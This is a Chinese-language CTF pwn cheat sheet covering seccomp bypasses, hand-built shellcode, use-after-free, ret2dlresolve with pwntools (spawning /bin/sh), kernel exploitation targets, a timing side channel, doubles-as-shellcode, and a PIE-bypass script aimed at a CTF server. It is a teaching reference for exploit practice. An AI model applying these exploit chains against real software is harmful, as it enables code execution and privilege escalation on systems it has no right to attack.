# CTF Pwn - 高级技术

## 目录
- [Seccomp 高级技术](#seccomp-advanced-techniques)
  - [openat2 绕过（新式模式）](#openat2-bypass-new-age-pattern)
  - [条件缓冲区地址限制](#conditional-buffer-address-restrictions)
  - [无重定位的 Shellcode 构造（pwntools）](#shellcode-construction-without-relocations-pwntools)
  - [从反汇编分析 Seccomp](#seccomp-analysis-from-disassembly)
- [ROP 链中的 rdx 控制](#rdx-control-in-rop-chains)
- [释放后使用（UAF）利用](#use-after-free-uaf-exploitation)
- [JIT 编译利用](#jit-compilation-exploits)
- [深奥语言 GOT 覆盖](#esoteric-language-got-overwrite)
- [通过进制转换实现堆重叠](#heap-overlap-via-base-conversion)
- [树数据结构栈分配不足](#tree-data-structure-stack-underallocation)
- [ret2dlresolve](#ret2dlresolve)
- [内核利用](#kernel-exploitation)（基础；完整内容见 [kernel.md](kernel.md)）
- [9 字节 test+je 时序泄漏（hxp 2018）](#9-byte-testje-timing-leak-hxp-2018)
- [RtlCaptureContext 确定性 Windows 栈泄漏（Insomnihack 2017）](#rtlcapturecontext-deterministic-windows-stack-leak-insomnihack-2017)
- [通过指数固定将 IEEE 754 double 用作 Shellcode（Kaspersky 2018）](#ieee-754-double-as-shellcode-via-exponent-fixing-kaspersky-2018)
- [通过一致的 glibc 加载基址 0x56555000 绕过 PIE（TAMUctf 2019）](#pie-bypass-via-consistent-glibc-load-base-0x56555000-tamuctf-2019)

**另请参见：** [heap-techniques.md](heap-techniques.md) — House of Apple 2、House of Einherjar、House of Orange/Spirit/Lore/Force、堆 grooming、自定义分配器利用（nginx、talloc）、经典 unlink、musl libc 堆、tcache stashing unlink

---

## Seccomp 高级技术

### openat2 绕过（新式模式）

`openat2`（系统调用 437，Linux 5.6+）在阻止 `open`/`openat` 的 seccomp 过滤器中经常被遗漏：
```python
# struct open_how { u64 flags; u64 mode; u64 resolve; }  = 24 bytes
# openat2(AT_FDCWD, filename, &open_how, sizeof(open_how))
```

### 条件缓冲区地址限制

针对缓冲区地址的 Seccomp `SCMP_CMP_LE`/`SCMP_CMP_GE`：
- 若 buf <= code_region + X，`read()` 被 KILL → 改为读取到高地址
- 若 buf >= code_region + Y，`write()` 被 KILL → 改为从低地址写入

**绕过：** 读取到允许的区域，再用 `rep movsb` 复制到允许写入的区域：
```nasm
lea rsi, [r14 + 0xc01]   ; buf > code_region+0xc00 (passes read check)
xor rax, rax              ; __NR_read
syscall
mov r13, rax
lea rsi, [r14 + 0xc01]   ; src (high)
lea rdi, [r14 + 0x200]   ; dst (low, < code_region+0x400)
mov rcx, r13
rep movsb
mov rdi, 1
lea rsi, [r14 + 0x200]   ; buf < code_region+0x400 (passes write check)
mov rdx, r13
mov rax, 1                ; __NR_write
syscall
```

### 无重定位的 Shellcode 构造（pwntools）

pwntools `asm()` 在存在前向标签引用时会失败。可通过手动 jmp/call 修复：

```python
body = asm('''
    pop rbx              /* rbx = address after call instruction */
    mov r14, rbx
    and r14, -4096       /* page-align for code_region base */
    mov rsi, rbx         /* filename pointer */
    /* ... rest of shellcode ... */
fail:
    mov rdi, 1
    mov rax, 60
    syscall
''')
call_offset = -(len(body) + 5)
call_instr = b'\xe8' + p32(call_offset & 0xffffffff)
jmp_instr = b'\xeb' + bytes([len(body)]) if len(body) < 128 else b'\xe9' + p32(len(body))
shellcode = jmp_instr + body + call_instr + b"filename.txt\x00"
# call pushes filename address onto stack, pop rbx retrieves it
```

### 从反汇编分析 Seccomp

```c
seccomp_rule_add(ctx, action, syscall_nr, arg_count, ...)
```

`scmp_arg_cmp` 结构体：`arg`（+0x00，uint）、`op`（+0x04，int）、`datum_a`（+0x08，u64）、`datum_b`（+0x10，u64）

SCMP_CMP 运算符：`NE=1, LT=2, LE=3, EQ=4, GE=5, GT=6, MASKED_EQ=7`

默认动作 `0x7fff0000` = `SCMP_ACT_ALLOW`

---

## ROP 链中的 rdx 控制

完整细节和代码示例请参见 [rop-and-shellcode.md](rop-and-shellcode.md#rdx-control-in-rop-chains)。

---

## 释放后使用（UAF）利用

**模式：** 提供创建/删除/查看菜单，其中 `free()` 不会将指针置空。

**经典 UAF 流程：**
1. 创建对象 A（分配包含函数指针的 chunk）
2. 通过 inspect/view 泄漏地址（绕过 PIE）
3. 释放对象 A（产生悬垂指针）
4. 分配**相同大小**的对象 B（通过 tcache 复用已释放的 chunk）
5. 对象 B 的数据用 `win()` 地址覆盖 A 的函数指针
6. 触发 A 的回调 -> 跳转到 `win()`

**关键洞察：** 两个结构体必须大小相同，tcache 才会复用该 chunk。

```python
create_report("sighting-0")  # 64-byte struct with callback ptr at +56
leak = inspect_report(0)      # Leak callback address for PIE bypass
pie_base = leak - redaction_offset
win_addr = pie_base + win_offset

delete_report(0)              # Free chunk, dangling pointer remains
create_signal(b"A"*56 + p64(win_addr))  # Same-size struct overwrites callback
analyze_report(0)             # Calls dangling pointer -> win()
```

---

## JIT 编译利用

**模式（Santa's Christmas Calculator）：** 指令编码中的差一错误导致机器码错位。

**利用流程：**
1. 找到触发错误指令形式的边界值（例如 128 与 127）
2. 错位的字节成为可执行指令
3. 控制 `rax` 以在无效解引用中存活（指向可写内存）
4. 将 shellcode 作为减法操作的操作数字节嵌入
5. 用 2 字节的 `jmp` 指令连接 4 字节的 shellcode 块

**2 字节指令 shellcode 技巧：**
- `push rdx; pop rsi` = 2 字节实现 `mov rsi, rdx`
- `xor eax, eax` = 2 字节（设置系统调用号）
- `not dl` = 2 字节（调整指针）
- 使用 `sys_read` 将完整 shellcode 暂存到 RWX 页，然后跳转过去

## 深奥语言 GOT 覆盖

**模式（Pikalang）：** 带无界纸带的 Brainfuck/Pikalang 解释器允许任意内存访问。

**利用：**
1. 纸带指针从已知缓冲区地址开始
2. 向前/向后移动指针以到达 GOT 条目（例如 `strlen@GOT`）
3. 逐字节用 `system()` 地址覆盖 GOT 条目
4. 下一次调用被覆盖的函数会触发 `system(controlled_string)`

**关键洞察：** 无界纸带 = 相对于缓冲区基址的任意读/写原语。

## 通过进制转换实现堆重叠

**模式（Santa's Base Converter）：** 以不同进制字符串存储的数字具有不同长度。

**利用：**
1. 以短表示的进制存储数字（例如 base-36）
2. 转换为更长表示的进制（例如 base-2/二进制）
3. 更长的字符串溢出到相邻堆 chunk 元数据
4. 被破坏的 chunk 与目标分配重叠

**受限字符集约束：** 仅可使用数字/字母（0-9、a-z），限制了可写入的字节值。

## 树数据结构栈分配不足

**模式（Christmas Trees）：** 不平衡的二叉树导致栈缓冲区分配不足。

**漏洞：** 栈分配基于平衡树假设（`2^depth` 个节点），但实际遍历不平衡树时使用的栈超过分配的缓冲区，导致溢出。

**利用：** 构造树结构使遍历溢出缓冲区 → 覆盖返回地址 → ret2win（如果启用 PIE 则部分覆盖）。

---

## ret2dlresolve

**模式：** 伪造 `Elf64_Sym` 和 `Elf64_Rela` 结构，诱使动态链接器在下一次 PLT 调用时解析任意函数（例如 `system`）。无需任何 libc 泄漏即可绕过 ASLR。

```python
from pwn import *

# pwntools has built-in ret2dlresolve support
rop = ROP(elf)
dlresolve = Ret2dlresolvePayload(elf, symbol="system", args=["/bin/sh"])

rop.read(0, dlresolve.data_addr)  # Read forged structures to known address
rop.ret2dlresolve(dlresolve)       # Trigger resolution

# Stage 1: Send ROP chain
io.sendline(flat({offset: rop.chain()}))

# Stage 2: Send forged dl-resolve payload
io.sendline(dlresolve.payload)
```

**手动方法（理解内部原理）：**
```python
# Forge at a writable address (e.g., .bss)
# 1. Fake Elf64_Rela: points PLT slot to our fake Elf64_Sym
# 2. Fake Elf64_Sym: st_name offset points to our "system" string
# 3. "system\x00" string

SYMTAB = elf.dynamic_value_by_tag('DT_SYMTAB')
STRTAB = elf.dynamic_value_by_tag('DT_STRTAB')
JMPREL = elf.dynamic_value_by_tag('DT_JMPREL')

# Calculate reloc_index so PLT stub pushes correct index
reloc_index = (fake_rela_addr - JMPREL) // 0x18  # sizeof(Elf64_Rela)

# Fake Elf64_Sym.st_name = offset from STRTAB to our "system" string
fake_sym_st_name = fake_string_addr - STRTAB
```

**关键洞察：** ret2dlresolve 可在没有任何泄漏的情况下工作。它利用延迟绑定机制：当 PLT 函数首次被调用时，动态链接器会查找符号名称并解析它。通过伪造查找结构，可以让它解析任意 libc 函数。可使用 pwntools 的 `Ret2dlresolvePayload` 实现自动化。

**要求：** Partial RELRO（Full RELRO 会在加载时解析所有符号，从而使该方法失效）。以及用于放置伪造结构的可写内存。

---

## 内核利用

全面的内核利用技术请参见 [kernel.md](kernel.md)。快速参考：

- 覆盖 `modprobe_path` 以获得 root 代码执行（需要 AAW）
- 通过伪造 vtable 和栈迁移实现 `tty_struct` kROP
- 使用 `userfaultfd` 实现确定性的竞争条件
- 使用 `tty_struct`、`poll_list`、`user_key_payload`、`seq_operations` 进行堆喷射
- KASLR/FGKASLR/SMEP/SMAP/KPTI 绕过技术
- 内核配置侦察检查清单

**基本模式（邻近用户态）：**
- 通过存在漏洞的 `lseek` 处理函数实现 OOB
- 使用 fork 进程进行堆 grooming
- 通过内核到用户态的缓冲区溢出利用 SUID 二进制
- 检查内核配置中被禁用的保护：
  - `CONFIG_SLAB_FREELIST_RANDOM=n` → 连续的堆 chunk
  - `CONFIG_SLAB_MERGE_DEFAULT=n` → 可预测的分配

---

## 9 字节 test+je 时序泄漏（hxp 2018）

**模式：** shellcode 槽位只有 9 字节——装不下完整的读/写。写入 7 字节的 `test BYTE PTR [rip+0x2], imm8`，后接 2 字节的 `je 0`（零标志置位时进入无限循环）。通过翻转立即数一次读取 flag 的一位，然后关闭套接字并测量往返时间：`<2 s` = 崩溃（该位与 imm 不同），`>2 s` = 挂起（该位匹配，循环触发）。

```asm
f6 05 02 00 00 00 X    test BYTE PTR [rip+0x2], X
74 fe                  je   0
```

**关键洞察：** 如果能把循环/崩溃的区别转化为 1 比特信道，即使 shellcode 预算很小仍可泄漏完整的 flag。任何在一个分支挂起、在另一个分支崩溃的操作都可行——`hlt`、缺页异常或显式无限循环。

**参考：** hxp CTF 2018 — yunospace，writeup 12570

---

## RtlCaptureContext 确定性 Windows 栈泄漏（Insomnihack 2017）

**模式：** 需要在不使用格式化字符串的情况下，对启用了 ASLR 的 Windows 进行栈泄漏。`ntdll!RtlCaptureContext(&ctx)` 会把当前寄存器集合（包括 `Rsp`）写入用户提供的 `CONTEXT` 结构体。从攻击者选择的代码中调用一次，然后从同一缓冲区读取 `ctx.Rsp`。

```c
CONTEXT ctx;
RtlCaptureContext(&ctx);
printf("rsp = %p\n", (void*)ctx.Rsp);
```

**关键洞察：** Windows NT API 提供了若干用于栈展开和异常处理的“转储寄存器状态”辅助函数。由于它们会将 `RSP` 原样复制到用户内存且没有随机化，因此在利用中可作为确定性的信息泄漏原语。

**参考：** Insomnihack 2017 — winworld，writeup 12876

---

## 通过指数固定将 IEEE 754 double 用作 Shellcode（Kaspersky 2018）

**模式：** 题目向缓冲区写入恰好六个 8 字节的 IEEE 754 double，然后计算 `(d1 + d2 + d3 + d4 + d5 + d6) / 6`——结果会被执行。强制每个加数的指数位为 `0x4330`（`1075 = 1023 + 52`），这样可得到能精确表示的 52 位整数，因此 double 加法行为等同于无舍入的整数加法。将目标 shellcode 编码为整数，选择 `d6` 使总和精确等于它。

```python
def shellcode_to_double(bytes_):
    # Pin exponent so the payload bits are preserved
    return struct.unpack('d', b'\x30\x43' + bytes_[:6])[0]

d1 = shellcode_to_double(sc[ 0: 6])
d2 = shellcode_to_double(sc[ 6:12])
d3 = shellcode_to_double(sc[12:18])
d4 = shellcode_to_double(sc[18:24])
d5 = shellcode_to_double(sc[24:30])
# d6 chosen so 6*target == d1+d2+d3+d4+d5+d6
target_int = int_from_shellcode(sc_full)
d6 = 6*target_int - (d1_int + d2_int + d3_int + d4_int + d5_int)
```

**关键洞察：** 只要指数域固定为 `bias + 52`，IEEE 754 double 就是无损的整数容器。任何“只能写入 N 个 double”的原语都等价于“可以写入 N×6 字节原始数据”，前提是你能控制指数位。对于 32 位 float（`bias + 23`）和 long double 同样成立。

**参考：** Kaspersky Industrial CTF 2018 — doubles，writeup 12324、12326

---

## 通过一致的 glibc 加载基址 0x56555000 绕过 PIE（TAMUctf 2019）

**模式（pwn2）：** 启用了 PIE 的 32 位 ELF，且没有泄漏原语。在将用户输入 `strcpy` 到 30 字节缓冲区后，程序会调用栈上的函数指针；覆盖该指针即可选择任意代码目标——但随机化的基址通常会阻止选择 `print_flag`。观察发现：在题目运行环境（以及许多 i386 PIE 二进制的默认 glibc 配置）中，加载器在多次运行间都把可执行文件放在固定基址 `0x56555000`。这使得 PIE 实际上成了一个已知偏移：`print_flag = 0x56555000 + 0x6dc`，无需任何泄漏即可到达。

```python
# `gdb -q ./pwn2` -> `info proc mappings`
# 0x56555000 0x56556000 0x1000    0x0 ./pwn2
# 0x56556000 0x56557000 0x1000    0x0 ./pwn2
# print_flag symbol offset: 0x6dc

from pwn import *

PIE_BASE = 0x56555000
print_flag = PIE_BASE + 0x6dc

payload  = cyclic(30)           # buffer(30) -> reaches the fn pointer slot
payload += p32(print_flag)      # overwrite var_C called after strcmp
io = remote('pwn.tamuctf.com', 4322)
io.sendline(payload)
io.interactive()
```

**关键洞察：** 许多发行版上的 32 位 PIE 会生成 `ET_DYN`，其默认 `mmap_base` 为 `0x56555000`，因为 `brk_randomization` 和 ASLR 熵都很小。如果 `info proc mappings` 在多次运行中显示相同基址（在题目容器中，或在启用了 `set disable-randomization on` 的 gdb 中），就把“随机”基址当作常量。在假定必须泄漏之前，务必枚举映射基址——同样的技巧也适用于在 `ulimit -s unlimited` 下启动的栈（基址确定地变为 `0x7fff_f000`）。

**参考：** TAMUctf 2019 — pwn2，writeup 13423
